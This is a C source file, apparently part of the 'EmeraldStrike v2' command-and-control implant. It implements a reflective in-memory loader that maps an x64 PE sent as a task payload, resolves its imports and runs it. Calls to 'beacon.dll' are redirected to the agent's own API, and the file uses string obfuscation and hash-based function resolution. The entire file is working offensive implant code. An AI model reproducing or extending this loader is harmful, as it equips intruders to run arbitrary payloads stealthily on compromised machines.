// EmeraldStrike v2 — BOF-PE loader (src/bof/pe_loader.cc, P3 W-B)
//
// Maps and executes a fully linked x64 PE (BOF-PE, NetSPI contract) in the
// agent process, on the tasking thread. Contract sources:
// docs/specs-v2/P3-execution-stack.md ("BOF-PE loader") and
// docs/specs-v2/reference-notes/bof-pe-contract.md section 2.
//
// Pipeline (frozen order):
//   parse PE from the task payload bytes (manual offsets — the -fpack-struct=8
//     struct-misread class applies to any included winnt.h struct; W-A
//     discipline carried over)
//   -> VirtualAlloc at the preferred ImageBase first (reloc-free path),
//      fallback anywhere; whole image RESERVE+COMMIT RW (no RWX at any
//      instant — the reference's PAGE_EXECUTE_WRITECOPY exec sections are
//      NOT reproduced; exec sections flip RX last)
//   -> copy headers + sections, SKIPPING PointerToRawData==0 and any
//      ".discard*" section (the standalone main()/fmt never lands)
//   -> relocations ONLY if mapped base != preferred (DIR64, HIGHLOW, HIGH,
//      LOW; ABSOLUTE skipped; anything else fails naming the type)
//   -> imports: every DLL except "beacon.dll" via LoadLibraryA +
//      GetProcAddress (API sets resolve through the loader's own api-set
//      provider; forwarders detected and followed once); "beacon.dll" is
//      NEVER loaded — each name resolves through bof_api_resolve and the
//      pointer is written directly into the IAT. BeaconInvokeStandalone
//      resolves to NULL per the frozen contract (standalone-only bridge).
//   -> section permissions: exec sections -> PAGE_EXECUTE_READ (zero RWX)
//   -> RtlAddFunctionTable(exception dir) — x64 unwind support
//   -> TLS callbacks (DLL_PROCESS_ATTACH) if a TLS directory exists
//   -> entry = FIRST export, called as go(packed, len) on the tasking thread
//   -> cleanup: RtlDeleteFunctionTable, VirtualFree(MEM_RELEASE)
//
// DllMain(ATTACH) is called for IMAGE_FILE_DLL images before entry; BOF-PE
// samples are EXEs so this is a no-op for them.

#include "config.h"
#ifdef INCLUDE_CMD_EXECUTE_BOFPE

#include "bof_loader.h"

// ── PE offsets (manual, little-endian) ──────────────────────────────────────
#define PE_MAX_SECTIONS   96
#define PE_MACHINE_AMD64  0x8664
#define PE_OPT_MAGIC_64   0x20B
#define IMAGE_FILE_DLL    0x2000

// section characteristics we branch on
#define SCN_CNT_CODE          0x00000020u
#define SCN_MEM_EXECUTE       0x20000000u
#define SCN_MEM_WRITE         0x80000000u

// base relocation types
#define RELB_ABSOLUTE 0
#define RELB_HIGH     1
#define RELB_LOW      2
#define RELB_HIGHLOW  3
#define RELB_DIR64    10

// step codes (failure report)
#define PSTEP_HEADER   1
#define PSTEP_ALLOC    2
#define PSTEP_MAP      3
#define PSTEP_RELOC    4
#define PSTEP_IMPORT   5
#define PSTEP_PROTECT  6
#define PSTEP_EXCEPT   7
#define PSTEP_TLS      8
#define PSTEP_ENTRY    9

static WORD _r16(const BYTE* p) {
    return (WORD)((WORD)p[0] | ((WORD)p[1] << 8));
}

static DWORD _r32(const BYTE* p) {
    return (DWORD)p[0] | ((DWORD)p[1] << 8) | ((DWORD)p[2] << 16) | ((DWORD)p[3] << 24);
}

static VOID _w32(BYTE* p, DWORD v) {
    p[0] = (BYTE)v; p[1] = (BYTE)(v >> 8);
    p[2] = (BYTE)(v >> 16); p[3] = (BYTE)(v >> 24);
}

static VOID _w64(BYTE* p, ULONG_PTR v) {
    for (int i = 0; i < 8; i++) p[i] = (BYTE)(v >> (8 * i));
}

static char* _append_u32(char* p, DWORD v) {
    char tmp[16];
    int ti = 0;
    if (v == 0) { *p++ = '0'; return p; }
    while (v > 0) { tmp[ti++] = (char)('0' + (v % 10)); v /= 10; }
    for (int j = ti - 1; j >= 0; j--) *p++ = tmp[j];
    return p;
}

static char* _append_x32(char* p, DWORD v) {
    const char* hex = XSTR("0123456789abcdef");
    for (int s = 28; s >= 0; s -= 4) *p++ = hex[(v >> s) & 0xF];
    return p;
}

static VOID _append_str(char** p, const char* s) {
    while (*s) *(*p)++ = *s++;
}

static VOID _copy_bounded(char* out, DWORD cap, const char* src, DWORD len) {
    DWORD i = 0;
    if (cap == 0) return;
    if (len > cap - 1) len = cap - 1;
    for (; i < len; i++) out[i] = src[i];
    out[i] = 0;
}

// RVA -> VA through the mapped image (caller guarantees rva < SizeOfImage)
static BYTE* _rva(BYTE* base, DWORD rva) { return base + rva; }

static const char* _pstep_name(DWORD step) {
    switch (step) {
        case PSTEP_HEADER:  return XSTR("PE header validation");
        case PSTEP_ALLOC:   return XSTR("image allocation");
        case PSTEP_MAP:     return XSTR("section mapping");
        case PSTEP_RELOC:   return XSTR("base relocation");
        case PSTEP_IMPORT:  return XSTR("import resolution");
        case PSTEP_PROTECT: return XSTR("section permissions");
        case PSTEP_EXCEPT:  return XSTR("exception table registration");
        case PSTEP_TLS:     return XSTR("TLS callbacks");
        case PSTEP_ENTRY:   return XSTR("entry lookup");
        default:            return XSTR("unknown");
    }
}

static VOID _pe_fail(PINSTANCE inst, PPACKAGE response, DWORD step,
                     const char* detail, DWORD gle) {
    char errbuf[224] = {0};
    char* p = errbuf;
    _append_str(&p, "execute_bofpe failed at step ");
    p = _append_u32(p, step);
    _append_str(&p, " (");
    _append_str(&p, _pstep_name(step));
    if (detail && detail[0]) {
        _append_str(&p, ": ");
        _copy_bounded(p, 96, detail, es_strlen(detail));
        while (*p) p++;
    }
    _append_str(&p, "), GLE=");
    p = _append_u32(p, gle);
    package_add_string(inst, response, errbuf);
    response->is_error = TRUE;
}

// Case-insensitive "beacon.dll" match over an import descriptor name.
static BOOL _is_beacon_dll(const BYTE* base, DWORD image_size, DWORD name_rva) {
    const char* target = XSTR("beacon.dll");
    if (name_rva + 11 > image_size) return FALSE;
    const char* s = (const char*)(base + name_rva);
    for (int i = 0; i < 11; i++) {
        char a = s[i];
        if (a >= 'A' && a <= 'Z') a = (char)(a + 32);
        if (a != target[i]) return FALSE;
    }
    return TRUE;
}

// Forwarder follow-through: GetProcAddress returns a pointer to the
// exporting DLL's forwarder string ("ntdll.RtlXxx" / "api-ms-..") for
// forwarded exports. Detect it (the pointer lands inside the module's
// mapped image AND the bytes look like 'name.name'), then LoadLibrary the
// left side and GetProcAddress the right. One level of recursion covers
// every real-world forwarder chain (api-set providers forward once).
static PVOID _resolve_forwarder(PINSTANCE inst, HMODULE hm, FARPROC maybe_fwd) {
    if (!hm || !maybe_fwd) return NULL;

    MEMORY_BASIC_INFORMATION mbi;
    if (!inst->Win32.VirtualQuery ||
        inst->Win32.VirtualQuery((LPCVOID)maybe_fwd, &mbi, sizeof(mbi)) != sizeof(mbi))
        return (PVOID)maybe_fwd;
    if (mbi.AllocationBase != (PVOID)hm)
        return (PVOID)maybe_fwd;   // ordinary export

    // Walk the string: a forwarder contains '.'; a data export would have
    // crashed the read only if it pointed at unmapped memory, which the
    // AllocationBase check above already excludes. Bound at 128 chars.
    char fwd[128] = {0};
    const char* s = (const char*)maybe_fwd;
    DWORD has_dot = 0;
    for (DWORD i = 0; i < sizeof(fwd) - 1 && s[i]; i++) {
        char c = s[i];
        if (c < 32 || c > 126) return (PVOID)maybe_fwd;   // not a string
        if (c == '.') has_dot = 1;
        fwd[i] = c;
    }
    if (!has_dot || !fwd[0]) return (PVOID)maybe_fwd;

    char mod[64] = {0};
    const char* dot = fwd;
    while (*dot && *dot != '.') dot++;
    _copy_bounded(mod, sizeof(mod), fwd, (DWORD)(dot - fwd));
    if (!mod[0] || !dot[1]) return (PVOID)maybe_fwd;

    // "<module>.dll" stack build
    char modstr[72];
    es_memcpy(modstr, mod, es_strlen(mod) + 1);
    char* tail = modstr + es_strlen(mod);
    es_memcpy(tail, (PVOID)".dll", 5);

    HMODULE hm2 = inst->Win32.LoadLibraryA(modstr);
    if (!hm2) return (PVOID)maybe_fwd;
    FARPROC fn = inst->Win32.GetProcAddress(hm2, dot + 1);
    return fn ? (PVOID)fn : (PVOID)maybe_fwd;
}

DWORD bof_execute_pe(PINSTANCE inst, BYTE* pe, DWORD pe_len,
                     BYTE* packed_args, DWORD packed_len,
                     PPACKAGE response) {
    DWORD step = PSTEP_HEADER;
    DWORD gle = 0;
    BYTE* image = NULL;
    BOOL  relocated = FALSE;
    PVOID fn_table = NULL;   // .pdata pointer passed to RtlAdd/DeleteFunctionTable
    DWORD except_rva = 0, except_size = 0;

    char detail[96] = {0};

    // ── Header validation (step 1) ──
    if (pe_len < 0x40 + 4 + 20 + 0x70) {
        _pe_fail(inst, response, PSTEP_HEADER, "truncated PE", 0);
        return PSTEP_HEADER;
    }
    if (_r16(pe) != 0x5A4D) {
        _pe_fail(inst, response, PSTEP_HEADER, "missing MZ magic", 0);
        return PSTEP_HEADER;
    }
    DWORD e_lfanew = _r32(pe + 0x3C);
    if (e_lfanew + 4 + 20 + 0x70 > pe_len) {
        _pe_fail(inst, response, PSTEP_HEADER, "PE header out of bounds", 0);
        return PSTEP_HEADER;
    }
    const BYTE* nt = pe + e_lfanew;
    if (nt[0] != 'P' || nt[1] != 'E' || nt[2] || nt[3]) {
        _pe_fail(inst, response, PSTEP_HEADER, "missing PE signature", 0);
        return PSTEP_HEADER;
    }
    const BYTE* coff = nt + 4;
    WORD machine = _r16(coff);
    if (machine != PE_MACHINE_AMD64) {
        _pe_fail(inst, response, PSTEP_HEADER,
                 "not an x64 PE (v2 is x64-only)", 0);
        return PSTEP_HEADER;
    }
    WORD nsec = _r16(coff + 2);
    WORD characteristics = _r16(coff + 18);
    if (nsec == 0 || nsec > PE_MAX_SECTIONS) {
        _pe_fail(inst, response, PSTEP_HEADER, "section count out of range", 0);
        return PSTEP_HEADER;
    }
    WORD opt_size = _r16(coff + 16);
    const BYTE* opt = coff + 20;
    if (opt_size < 0x70 || _r16(opt) != PE_OPT_MAGIC_64) {
        _pe_fail(inst, response, PSTEP_HEADER, "missing PE32+ optional header", 0);
        return PSTEP_HEADER;
    }
    DWORD entry_rva    = _r32(opt + 16);   // (unused: first export wins, kept for diagnostics)
    ULONG_PTR pref_base = (ULONG_PTR)_r32(opt + 24) | ((ULONG_PTR)_r32(opt + 28) << 32);
    DWORD size_of_image = _r32(opt + 56);   // PE32+: SizeOfImage @ opt+56
    DWORD size_of_hdrs  = _r32(opt + 60);   // PE32+: SizeOfHeaders @ opt+60
    DWORD n_dirs        = _r32(opt + 108);
    const BYTE* dirs    = opt + 112;
    (void)entry_rva;

    if (size_of_image == 0 || size_of_image > 0x40000000u) {   // sane cap: 1GB
        _pe_fail(inst, response, PSTEP_HEADER, "SizeOfImage out of range", 0);
        return PSTEP_HEADER;
    }
    if (size_of_hdrs == 0 || size_of_hdrs > size_of_image) {
        _pe_fail(inst, response, PSTEP_HEADER, "SizeOfHeaders out of range", 0);
        return PSTEP_HEADER;
    }
    if (e_lfanew + 4 + 20 + (DWORD)opt_size + (DWORD)nsec * 40 > pe_len) {
        _pe_fail(inst, response, PSTEP_HEADER, "section table out of bounds", 0);
        return PSTEP_HEADER;
    }
    const BYTE* sect = opt + opt_size;

    // data directories we need (bounds-checked against NumberOfRvaAndSizes)
    DWORD exp_rva = 0, exp_size = 0;
    DWORD imp_rva = 0, imp_size = 0;
    if (n_dirs > 0) { exp_rva = _r32(dirs + 0);  exp_size = _r32(dirs + 4); }
    if (n_dirs > 1) { imp_rva = _r32(dirs + 8);  imp_size = _r32(dirs + 12); }
    if (n_dirs > 3) { except_rva = _r32(dirs + 24); except_size = _r32(dirs + 28); }

    // ── Allocation (step 2): preferred base first, RW, no RWX ever ──
    image = (BYTE*)inst->Win32.VirtualAlloc((LPVOID)pref_base, (SIZE_T)size_of_image,
                                            MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!image) {
        image = (BYTE*)inst->Win32.VirtualAlloc(NULL, (SIZE_T)size_of_image,
                                                MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    }
    if (!image) {
        gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
        _pe_fail(inst, response, PSTEP_ALLOC, "VirtualAlloc failed", gle);
        return PSTEP_ALLOC;
    }
    relocated = ((ULONG_PTR)image != pref_base);

    // ── Map (step 3): headers + sections, skip .discard* / BSS ──
    if (size_of_hdrs > pe_len) {
        _pe_fail(inst, response, PSTEP_MAP, "headers larger than payload", 0);
        goto fail_free;
    }
    es_memcpy(image, pe, size_of_hdrs);

    for (WORD i = 0; i < nsec; i++) {
        const BYTE* s = sect + (DWORD)i * 40;
        char sname[9] = {0};
        _copy_bounded(sname, sizeof(sname), (const char*)s, 8);
        DWORD vsize = _r32(s + 8);
        DWORD va    = _r32(s + 12);
        DWORD rawsz = _r32(s + 16);
        DWORD rawptr= _r32(s + 20);

        // .discard* never maps (standalone main + arg fmt) — first 8 chars
        BOOL discard = (sname[0] == '.' && sname[1] == 'd' && sname[2] == 'i' &&
                        sname[3] == 's' && sname[4] == 'c' && sname[5] == 'a' &&
                        sname[6] == 'r' && sname[7] == 'd');
        if (discard || rawsz == 0 || rawptr == 0) continue;

        if (rawptr + rawsz > pe_len || (ULONG64)va + (ULONG64)vsize > size_of_image) {
            step = PSTEP_MAP;
            _copy_bounded(detail, sizeof(detail), sname, 8);
            _pe_fail(inst, response, step, detail, 0);
            goto fail_free;
        }
        DWORD copy = vsize && vsize < rawsz ? vsize : rawsz;
        es_memcpy(_rva(image, va), pe + rawptr, copy);
    }

    // ── Relocations (step 4): only when the preferred base was lost ──
    if (relocated) {
        LONG_PTR delta = (LONG_PTR)((ULONG_PTR)image - pref_base);
        if (n_dirs > 5) {
            DWORD rel_rva  = _r32(dirs + 40);
            DWORD rel_size = _r32(dirs + 44);
            if (rel_rva && rel_size) {
                if ((ULONG64)rel_rva + rel_size > size_of_image) {
                    step = PSTEP_RELOC;
                    _pe_fail(inst, response, step, "reloc dir out of image", 0);
                    goto fail_free;
                }
                BYTE* rel = _rva(image, rel_rva);
                DWORD off = 0;
                while (off + 8 <= rel_size) {
                    DWORD page_rva  = _r32(rel + off);
                    DWORD block_sz  = _r32(rel + off + 4);
                    if (block_sz < 8 || off + block_sz > rel_size) {
                        step = PSTEP_RELOC;
                        _pe_fail(inst, response, step, "corrupt reloc block", 0);
                        goto fail_free;
                    }
                    DWORD count = (block_sz - 8) / 2;
                    for (DWORD e = 0; e < count; e++) {
                        WORD entry = _r16(rel + off + 8 + e * 2);
                        WORD type  = (WORD)(entry >> 12);
                        WORD r_off = (WORD)(entry & 0x0FFF);
                        BYTE* p = _rva(image, page_rva + r_off);
                        switch (type) {
                            case RELB_ABSOLUTE: break;
                            case RELB_HIGH: {
                                WORD v = _r16(p);
                                LONG_PTR t = (LONG_PTR)(SHORT)v + (delta >> 16);
                                _w32(p, 0);   // clear, write as 16-bit below
                                p[0] = (BYTE)((ULONG_PTR)t & 0xFF);
                                p[1] = (BYTE)(((ULONG_PTR)t >> 8) & 0xFF);
                                break;
                            }
                            case RELB_LOW: {
                                WORD v = _r16(p);
                                LONG_PTR t = (LONG_PTR)(SHORT)v + delta;
                                p[0] = (BYTE)((ULONG_PTR)t & 0xFF);
                                p[1] = (BYTE)(((ULONG_PTR)t >> 8) & 0xFF);
                                break;
                            }
                            case RELB_HIGHLOW: {
                                DWORD v = _r32(p);
                                _w32(p, (DWORD)((LONG_PTR)(LONG)v + delta));
                                break;
                            }
                            case RELB_DIR64: {
                                ULONG_PTR v = *(ULONG_PTR*)p;
                                _w64(p, v + (ULONG_PTR)delta);
                                break;
                            }
                            default: {
                                step = PSTEP_RELOC;
                                char* dp = detail;
                                _append_str(&dp, "unsupported reloc type 0x");
                                dp = _append_x32(dp, type);
                                *dp = 0;
                                _pe_fail(inst, response, step, detail, 0);
                                goto fail_free;
                            }
                        }
                    }
                    off += block_sz;
                }
            }
        }
    }

    // ── Imports (step 5): beacon.dll intercepted, everything else loaded ──
    if (imp_rva && imp_size) {
        DWORD desc_off = 0;
        while (desc_off + 20 <= imp_size) {
            const BYTE* d = _rva(image, imp_rva + desc_off);
            DWORD oft_rva = _r32(d);       // OriginalFirstThunk (hint/name table)
            DWORD name_rva = _r32(d + 12);
            DWORD ft_rva  = _r32(d + 16);  // FirstThunk (IAT)
            if (!name_rva && !ft_rva) break;   // all-zero terminator
            desc_off += 20;

            if ((ULONG64)ft_rva + 8 > size_of_image ||
                (ULONG64)name_rva + 12 > size_of_image) {
                step = PSTEP_IMPORT;
                _pe_fail(inst, response, step, "import descriptor out of image", 0);
                goto fail_free;
            }

            BOOL beacon = _is_beacon_dll(image, size_of_image, name_rva);
            HMODULE hm = NULL;
            if (!beacon) {
                char modname[72] = {0};
                // bounded read of the module name (NUL inside the image)
                {
                    const char* s = (const char*)(image + name_rva);
                    DWORD i = 0;
                    while (i < 64 && name_rva + i < size_of_image && s[i]) { modname[i] = s[i]; i++; }
                }
                if (!modname[0]) {
                    step = PSTEP_IMPORT;
                    _pe_fail(inst, response, step, "empty import module name", 0);
                    goto fail_free;
                }
                hm = inst->Win32.LoadLibraryA(modname);
                if (!hm) {
                    gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
                    step = PSTEP_IMPORT;
                    _pe_fail(inst, response, step, modname, gle);
                    goto fail_free;
                }
            }

            // walk the thunks: prefer OFT (names), write into FT (IAT)
            DWORD thunk_rva = oft_rva ? oft_rva : ft_rva;
            DWORD t_off = 0;
            for (;;) {
                if ((ULONG64)thunk_rva + t_off + 8 > size_of_image ||
                    (ULONG64)ft_rva + t_off + 8 > size_of_image) {
                    step = PSTEP_IMPORT;
                    _pe_fail(inst, response, step, "import thunk out of image", 0);
                    goto fail_free;
                }
                ULONGLONG thunk = *(ULONGLONG*)_rva(image, thunk_rva + t_off);
                if (thunk == 0) break;   // terminator
                BYTE* iat = _rva(image, ft_rva + t_off);

                if (thunk & 0x8000000000000000ULL) {
                    // import by ordinal
                    if (beacon) {
                        step = PSTEP_IMPORT;
                        _pe_fail(inst, response, step,
                                 "beacon.dll import by ordinal is not supported", 0);
                        goto fail_free;
                    }
                    DWORD ord = (DWORD)(thunk & 0xFFFFFFFF);
                    FARPROC fn = inst->Win32.GetProcAddress(hm, (LPCSTR)(ULONG_PTR)ord);
                    if (!fn) {
                        gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
                        step = PSTEP_IMPORT;
                        char* dp = detail;
                        _append_str(&dp, "ordinal ");
                        dp = _append_u32(dp, ord);
                        *dp = 0;
                        _pe_fail(inst, response, step, detail, gle);
                        goto fail_free;
                    }
                    *(PVOID*)iat = _resolve_forwarder(inst, hm, fn);
                } else {
                    DWORD hn_rva = (DWORD)thunk;
                    if ((ULONG64)hn_rva + 2 > size_of_image) {
                        step = PSTEP_IMPORT;
                        _pe_fail(inst, response, step, "hint/name out of image", 0);
                        goto fail_free;
                    }
                    const char* fname = (const char*)(image + hn_rva + 2);
                    char fname_buf[96] = {0};
                    {
                        DWORD i = 0;
                        while (i < 95 && hn_rva + 2 + i < size_of_image && fname[i]) {
                            fname_buf[i] = fname[i]; i++;
                        }
                    }
                    if (!fname_buf[0]) {
                        step = PSTEP_IMPORT;
                        _pe_fail(inst, response, step, "empty import name", 0);
                        goto fail_free;
                    }

                    if (beacon) {
                        // frozen contract: BeaconInvokeStandalone -> NULL
                        // (only ever called when running standalone; the IAT
                        // entry is allowed to be null for this one name)
                        const char* standalone = XSTR("BeaconInvokeStandalone");
                        BOOL is_standalone = TRUE;
                        for (int i = 0; i < 22; i++) {
                            if (fname_buf[i] != standalone[i]) { is_standalone = FALSE; break; }
                        }
                        PVOID target = NULL;
                        if (!is_standalone) {
                            target = bof_api_resolve(fname_buf);
                            if (!target) {
                                step = PSTEP_IMPORT;
                                _pe_fail(inst, response, step, fname_buf, 0);
                                goto fail_free;
                            }
                        }
                        *(PVOID*)iat = target;   // written straight into the IAT
                    } else {
                        FARPROC fn = inst->Win32.GetProcAddress(hm, fname_buf);
                        if (!fn) {
                            gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
                            step = PSTEP_IMPORT;
                            _pe_fail(inst, response, step, fname_buf, gle);
                            goto fail_free;
                        }
                        *(PVOID*)iat = _resolve_forwarder(inst, hm, fn);
                    }
                }
                t_off += 8;
            }
        }
    }

    // ── Section permissions (step 6): exec sections RX, zero RWX ──
    for (WORD i = 0; i < nsec; i++) {
        const BYTE* s = sect + (DWORD)i * 40;
        DWORD chars = _r32(s + 36);
        if (!(chars & SCN_MEM_EXECUTE)) continue;
        DWORD va    = _r32(s + 12);
        DWORD vsize = _r32(s + 8);
        if (!vsize) continue;
        DWORD old_protect = 0;
        SIZE_T prot_size = vsize;
        // round the tail up to the page: VirtualProtect works page-granular
        prot_size = (prot_size + 0xFFF) & ~(SIZE_T)0xFFF;
        if ((ULONG64)va + prot_size > ((size_of_image + 0xFFF) & ~0xFFFu))
            prot_size = size_of_image - va;
        if (!inst->Win32.VirtualProtect(_rva(image, va), prot_size,
                                        PAGE_EXECUTE_READ, &old_protect)) {
            gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
            step = PSTEP_PROTECT;
            _pe_fail(inst, response, step, NULL, gle);
            goto fail_free;
        }
    }

    // ── Exception tables (step 7): x64 unwind via RtlAddFunctionTable ──
    if (except_rva && except_size) {
        typedef BOOLEAN (WINAPI *fnAddFnTbl)(PVOID, DWORD, ULONG64);
        typedef BOOLEAN (WINAPI *fnDelFnTbl)(PVOID);
        fnAddFnTbl add_tbl = (fnAddFnTbl)resolve_function(inst->Modules.Ntdll,
            hash_string_djb2(XSTR("RtlAddFunctionTable")));
        fnDelFnTbl del_tbl = (fnDelFnTbl)resolve_function(inst->Modules.Ntdll,
            hash_string_djb2(XSTR("RtlDeleteFunctionTable")));
        if (!add_tbl || !del_tbl) {
            step = PSTEP_EXCEPT;
            _pe_fail(inst, response, step, "RtlAdd/DeleteFunctionTable unresolved", 0);
            goto fail_free;
        }
        if ((ULONG64)except_rva + except_size > size_of_image) {
            step = PSTEP_EXCEPT;
            _pe_fail(inst, response, step, "exception dir out of image", 0);
            goto fail_free;
        }
        DWORD entries = except_size / 12;
        PVOID pdata = _rva(image, except_rva);
        if (!add_tbl(pdata, entries, (ULONG64)image)) {
            step = PSTEP_EXCEPT;
            _pe_fail(inst, response, step, "RtlAddFunctionTable rejected the table", 0);
            goto fail_free;
        }
    }

    // ── TLS callbacks (step 8): DLL_PROCESS_ATTACH, best effort ──
    if (n_dirs > 9) {
        DWORD tls_rva = _r32(dirs + 72);
        DWORD tls_size = _r32(dirs + 76);
        if (tls_rva && tls_size >= 24) {
            if ((ULONG64)tls_rva + tls_size <= size_of_image) {
                BYTE* tls = _rva(image, tls_rva);
                ULONG_PTR cb_rva = *(ULONG_PTR*)(tls + 24);
                // x64 TLS dir: AddressOfCallBacks is a VA in the dir but the
                // mapped image still carries the LINK-TIME VA; normalize by
                // trying both interpretations against the image bounds.
                ULONG_PTR cb_va = cb_rva;
                BYTE* cb = NULL;
                if ((ULONG_PTR)cb_va >= (ULONG_PTR)image &&
                    (ULONG_PTR)cb_va < (ULONG_PTR)image + size_of_image) {
                    cb = (BYTE*)cb_va;   // pre-relocated VA
                } else if (cb_rva < size_of_image) {
                    cb = _rva(image, (DWORD)cb_rva);   // unrelocated RVA
                }
                if (cb) {
                    typedef VOID (WINAPI *tls_cb_t)(PVOID, DWORD, PVOID);
                    while (*(ULONGLONG*)cb) {
                        ((tls_cb_t)*(ULONGLONG*)cb)((PVOID)image, 1 /*DLL_PROCESS_ATTACH*/, NULL);
                        cb += 8;
                        if ((ULONG_PTR)cb >= (ULONG_PTR)image + size_of_image) break;
                    }
                }
            }
        }
    }

    // ── DllMain for DLL images ──
    if (characteristics & IMAGE_FILE_DLL) {
        typedef BOOL (WINAPI *dllmain_t)(PVOID, DWORD, PVOID);
        DWORD dll_rva = entry_rva;
        if (dll_rva && dll_rva < size_of_image) {
            ((dllmain_t)_rva(image, dll_rva))((PVOID)image, 1 /*DLL_PROCESS_ATTACH*/, NULL);
        }
    }

    // ── Entry (step 9): FIRST export as go(packed, len) ──
    {
        PVOID entry = NULL;
        if (exp_rva && exp_size >= 40) {
            if ((ULONG64)exp_rva + 40 <= size_of_image) {
                BYTE* ed = _rva(image, exp_rva);
                DWORD n_funcs = _r32(ed + 20);
                DWORD funcs_rva = _r32(ed + 28);
                if (n_funcs && funcs_rva &&
                    (ULONG64)funcs_rva + 8 <= size_of_image) {
                    DWORD fn0_rva = _r32(_rva(image, funcs_rva));
                    if (fn0_rva && fn0_rva < size_of_image) {
                        entry = _rva(image, fn0_rva);
                    }
                }
            }
        }
        if (!entry) {
            step = PSTEP_ENTRY;
            _pe_fail(inst, response, step,
                     "no export table or empty export directory", 0);
            goto fail_free;
        }

        // go is RX; the section flip happened at step 6 — verify and fail
        // loudly rather than execute from un-protected memory
        MEMORY_BASIC_INFORMATION mbi;
        if (!inst->Win32.VirtualQuery(entry, &mbi, sizeof(mbi)) ||
            mbi.Protect != PAGE_EXECUTE_READ) {
            step = PSTEP_PROTECT;
            _pe_fail(inst, response, step,
                     "entry point not PAGE_EXECUTE_READ (zero-RWX violation)", 0);
            goto fail_free;
        }

        typedef VOID (*PE_ENTRY)(char* args, int len);
        ((PE_ENTRY)entry)((char*)packed_args, (int)packed_len);
    }

    // ── Cleanup ──
    if (fn_table) {
        typedef BOOLEAN (WINAPI *fnDelFnTbl)(PVOID);
        fnDelFnTbl del_tbl = (fnDelFnTbl)resolve_function(inst->Modules.Ntdll,
            hash_string_djb2(XSTR("RtlDeleteFunctionTable")));
        if (del_tbl) del_tbl(fn_table);
    }
    inst->Win32.VirtualFree(image, 0, MEM_RELEASE);
    return 0;

fail_free:
    if (fn_table) {
        typedef BOOLEAN (WINAPI *fnDelFnTbl)(PVOID);
        fnDelFnTbl del_tbl = (fnDelFnTbl)resolve_function(inst->Modules.Ntdll,
            hash_string_djb2(XSTR("RtlDeleteFunctionTable")));
        if (del_tbl) del_tbl(fn_table);
    }
    inst->Win32.VirtualFree(image, 0, MEM_RELEASE);
    return step;
}

#endif // INCLUDE_CMD_EXECUTE_BOFPE
